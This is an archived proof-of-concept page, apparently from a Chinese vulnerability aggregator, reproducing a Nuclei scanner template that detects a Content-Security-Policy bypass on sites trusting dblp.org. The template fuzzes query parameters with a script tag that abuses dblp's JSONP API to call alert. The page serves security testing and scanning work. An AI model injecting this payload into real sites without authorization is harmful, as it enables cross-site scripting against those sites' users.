---
title: 'dblp-csp-bypass: Content-Security-Policy Bypass - DBLP'
cve: ''
severity: 中危
type: ''
vendor: ''
product: dblp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/dblp-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/FppfobA4AqIJH-75fUgnHbGDFPl7OJs0IqCdgpD8r7mnfbtsYpZTKhkZBh5eUj37oFsWoK0xgINtnvSbrNRBNNu-XqPROb7jCo_B
references:
- https://dblp.org/rec/conf/uss/CalzavaraRB17
- https://dblp.org/rec/conf/ccs/CalzavaraRB16
- https://dblp.org/rec/conf/www/SomeBR17
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.cobalt.io/blog/csp-and-bypasses
- https://cspbypass.com/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
---

# dblp-csp-bypass: Content-Security-Policy Bypass - DBLP

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FppfobA4AqIJH-75fUgnHbGDFPl7OJs0IqCdgpD8r7mnfbtsYpZTKhkZBh5eUj37oFsWoK0xgINtnvSbrNRBNNu-XqPROb7jCo_B) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：dblp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: dblp-csp-bypass

info:
  name: Content-Security-Policy Bypass - DBLP
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,dblp,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "dblp.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: dblp_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://dblp.org/search/venue/api?q=&h=1000&c=0&rd=1a&format=jsonp&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "dblp_csp_xss == true"
# digest: 4a0a00473045022100e71c778e6916b00b1c4c04ba66cb2d8a4d24c806ad8ba1e8da7c0b34b429a535022031ca804a783eed70071c41d3e655abbb667d1081c189e85e8f0fed74d8cf7394:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dblp-csp-bypass-content-security-policy-bypass-dblp.yaml`](../../pocs/2025/2025_dblp-csp-bypass-content-security-policy-bypass-dblp.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/dblp-csp-bypass.yaml
- https://dblp.org/rec/conf/uss/CalzavaraRB17
- https://dblp.org/rec/conf/ccs/CalzavaraRB16
- https://dblp.org/rec/conf/www/SomeBR17
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.cobalt.io/blog/csp-and-bypasses
- https://cspbypass.com/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
